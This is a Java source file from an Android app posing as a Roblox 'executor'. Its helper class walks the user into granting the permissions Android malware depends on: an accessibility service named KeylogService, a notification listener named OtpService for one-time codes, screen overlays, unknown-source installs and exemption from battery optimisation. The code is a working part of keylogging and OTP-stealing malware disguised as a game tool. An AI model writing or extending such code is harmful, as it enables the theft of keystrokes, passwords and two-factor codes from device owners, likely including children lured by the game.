package com.roblox.executor;

import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.os.Build;
import android.os.PowerManager;
import android.provider.Settings;

public class Portas {

    public static void restritas(Context c) {
        try {
            Intent i = new Intent("android.settings.MANAGE_APP_SPECIFIC_SETTINGS");
            i.putExtra("package", c.getPackageName());
            c.startActivity(i);
        } catch (Throwable t) {
            try {
                Intent i2 = new Intent("android.settings.MANAGE_UNKNOWN_APP_SOURCES",
                        Uri.parse("package:" + c.getPackageName()));
                c.startActivity(i2);
            } catch (Throwable ignored) { }
        }
    }

    public static boolean acessibilidadeOk(Context c) {
        try {
            String p = Settings.Secure.getString(c.getContentResolver(),
                    Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
            if (p == null) return false;
            return p.contains(c.getPackageName() + "/" + KeylogService.class.getName())
                    || p.contains(c.getPackageName() + "/.KeylogService");
        } catch (Throwable t) { return false; }
    }

    public static void acessibilidade(Context c) {
        try {
            Intent i = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            c.startActivity(i);
        } catch (Throwable t) {
            try { c.startActivity(new Intent(Settings.ACTION_SETTINGS)); }
            catch (Throwable ignored) { }
        }
    }

    public static boolean sobreposto(Context c) {
        try { return Settings.canDrawOverlays(c); }
        catch (Throwable t) { return false; }
    }

    public static void sobrepor(Context c) {
        try {
            Intent i = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:" + c.getPackageName()));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            c.startActivity(i);
        } catch (Throwable t) {
            try {
                c.startActivity(new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION));
            } catch (Throwable ignored) { }
        }
    }

    public static boolean notificacoesOk(Context c) {
        try {
            String p = Settings.Secure.getString(c.getContentResolver(),
                    "enabled_notification_listeners");
            return p != null && p.contains(c.getPackageName());
        } catch (Throwable t) { return false; }
    }

    public static void notificacoes(Context c) {
        try {
            if (Build.VERSION.SDK_INT >= 30) {
                Intent i = new Intent("android.settings.NOTIFICATION_LISTENER_DETAIL_SETTINGS");
                i.putExtra("android.provider.extra.NOTIFICATION_LISTENER_COMPONENT_NAME",
                        new ComponentName(c, OtpService.class).flattenToString());
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                c.startActivity(i);
            } else {
                Intent i = new Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS");
                i.putExtra(":settings:fragment_args_key", c.getPackageName());
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                c.startActivity(i);
            }
        } catch (Throwable t) {
            try {
                Intent i = new Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS");
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                c.startActivity(i);
            } catch (Throwable ignored) { }
        }
    }

    public static boolean bateriaOk(Context c) {
        try {
            PowerManager pm = (PowerManager) c.getSystemService(Context.POWER_SERVICE);
            if (pm == null) return false;
            return pm.isIgnoringBatteryOptimizations(c.getPackageName());
        } catch (Throwable t) { return false; }
    }

    public static void bateria(Context c) {
        try {
            Intent i = new Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:" + c.getPackageName()));
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            c.startActivity(i);
        } catch (Throwable t) {
            try {
                Intent i2 = new Intent(Settings.ACTION_IGNORE_BATTERY_OPTIMIZATION_SETTINGS);
                i2.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                c.startActivity(i2);
            } catch (Throwable ignored) { }
        }
    }
}
